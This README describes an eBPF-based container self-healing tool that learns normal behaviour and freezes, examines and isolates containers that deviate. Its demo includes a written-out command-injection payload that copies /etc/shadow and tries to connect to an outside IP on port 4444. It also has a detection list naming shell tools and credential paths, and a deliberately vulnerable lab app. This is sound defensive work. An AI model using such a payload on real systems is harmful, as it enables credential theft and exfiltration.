# eBPF Container Self-Healer

## The problem (in one line)
When a hacker breaks into a container, security teams usually find out minutes or hours later — by then the data is gone.

## The idea (in one line)
Watch every container from **inside the Linux kernel**, learn what "normal" looks like, and the moment it does something new and dangerous, **freeze it in milliseconds**, save the evidence, and unplug its network.

```
 kernel (eBPF probes) ──> sensor ──> daemon
   exec / open / connect             │
                                     ├─ learning mode:    remember normal behavior   -> baseline.json
                                     └─ enforcement mode: new + dangerous?
                                            │ yes
                                            ▼
                         1) FREEZE (cgroup.freeze)  2) FORENSICS  3) DISCONNECT network
```

---

## Words you need to know

| Word | Simple meaning |
|---|---|
| **Container** | A small isolated box that runs one app (Docker). |
| **Kernel** | The core of Linux — every program has to ask it to run programs, open files, or connect. |
| **eBPF** | Tiny safe programs you load *into the kernel* to watch those requests as they happen. |
| **bpftrace** | A tool to write eBPF probes in a few lines. |
| **cgroup** | The kernel's "group" for a container. Each has an id, and a `cgroup.freeze` switch. |
| **Baseline** | The list of things a container normally does. |
| **Forensics** | Evidence collected after an attack (which processes, which files, which connections). |

---

## How it works

### Step 1 — watch the kernel (`sensor/probes.bt`)
```c
tracepoint:syscalls:sys_enter_execve   { printf("EXEC %llu %d %s %s ...", cgroup, pid, comm, str(args.filename)); }
tracepoint:syscalls:sys_enter_openat   { printf("OPEN ...") }
tracepoint:sock:inet_sock_set_state /args.newstate == 2/ { printf("CONN ... %s %d", ntop(args.daddr), args.dport); }
```
`cgroup` tells us **which container** did it. `sensor/sensor.py` turns the cgroup id into a container id
(cgroup id = inode number of `/sys/fs/cgroup/docker/<container-id>`).

### Step 2 — learning mode (`src/selfheal/baseline.py`)
Normal traffic runs against the demo app for 15 s. Everything seen goes into a set:
```
learned selfheal-lab: exec /bin/sh
learned selfheal-lab: exec /usr/bin/ping
learned selfheal-lab: open /etc/hosts      ... 39 files, 2 programs
```
Paths are normalized so random parts don't look "new": `/proc/1234/stat → /proc/*/stat`, `/tmp/x8f2 → /tmp/*`.

### Step 3 — enforcement mode (`src/selfheal/detector.py`)
Anything **not** in the baseline gets a severity:
```python
new program that is a shell/network tool (sh, nc, curl, python, cat…)  -> high
opening /etc/shadow, ~/.ssh, /proc/*/environ, docker.sock…            -> high
connecting to an outside IP                                           -> high
connecting to a new inside IP / any other new program                 -> medium
any other new file                                                    -> low
respond when: one high, or 10 points within 10 seconds
```

### Step 4 — respond (`src/selfheal/responder.py`)
```python
if info["Config"]["Labels"].get("selfhealer.watch") != "true": refuse   # never touch other containers
self.sensor.freeze(cid)        # writes "1" into /sys/fs/cgroup/docker/<id>/cgroup.freeze -> all processes stop
self.sensor.procs(cid)         # process tree, open files, TCP sockets (read from /proc while frozen)
self.run("diff", cid)          # which files changed (docker diff)
self.run("network", "disconnect", "-f", net, cid)   # unplug every network
```

### Input — the attack
The demo app has a command-injection bug (`lab/app.py`: `shell=True` with user input). The attacker sends:
```
/ping?host=127.0.0.1; cat /etc/shadow > /tmp/loot; sleep 2; python3 -c "...connect('203.0.113.10', 4444)"
```
(steal the password file, wait, then send it out)

### Output (real, `demo-output.txt`)
```
--- 5 s of normal traffic in enforcement mode (should be silent) ---
incidents during normal traffic: 0

⚠️  selfheal-lab: [low]  new-file /tmp/*
⚠️  selfheal-lab: [high] new-process /usr/bin/cat /etc/shadow
🧊 froze selfheal-lab 30.5 ms after the triggering event
🔌 disconnected selfheal-lab from selfheal-net

timeline: {'frozen_after_ms': 30.5, 'forensics_after_ms': 259.8, 'isolated_after_ms': 389.0}   cgroup frozen: True
files the attacker left: ['A /tmp/loot']
exfil connection to 203.0.113.10 attempted: no — frozen first
processes:
   70128 S python3 -u /app/app.py
   71274 S /bin/sh -c ping -c 1 -W 1 127.0.0.1; cat /etc/shadow > /tmp/loot; sleep 2; python3 -c "imp…
   71277 S sleep 2          <- caught here, the "send it out" step never ran
```
Full report: `incidents/20261210-114934-selfheal-lab/report.md`.

**Honest note:** `cat` already read `/etc/shadow` before the freeze (30 ms is slower than one `cat`). What was stopped is the **next** step: sending it out. The evidence (`/tmp/loot`, the exact injected command) is kept.

### Tests without Docker
`tests/fixtures/attack_events.jsonl` is a real capture from the sensor (normal traffic + attack). The test replays it:
nothing is flagged during normal traffic, and the response fires exactly on `cat /etc/shadow`.
The responder is tested with a fake Docker: no label → nothing is frozen.

---

## Why it's interesting (interview talking points)
- **eBPF in the kernel**: sees every exec/open/connect, even from tools the attacker brings — no agent inside the container.
- **Freeze, don't kill**: killing destroys evidence; freezing keeps processes and memory for investigation.
- **Kernel-speed freeze**: writing `cgroup.freeze` directly skips dockerd (the same switch `docker pause` uses). Side effect: `docker ps` still says "running".
- **Learned baseline, zero rules to write**; 0 false alarms on normal traffic in the demo.
- **Opt-in safety**: only containers labeled `selfhealer.watch=true` can be touched.
- **Limits**: a 15 s baseline is small (real use needs hours + a review step); exec of programs already in the baseline (e.g. `sh`) is not flagged by itself.

## Tech stack
eBPF (bpftrace tracepoints) · Linux cgroup v2 freezer · Docker · Python (daemon, detector, forensics) · pytest (7 tests)
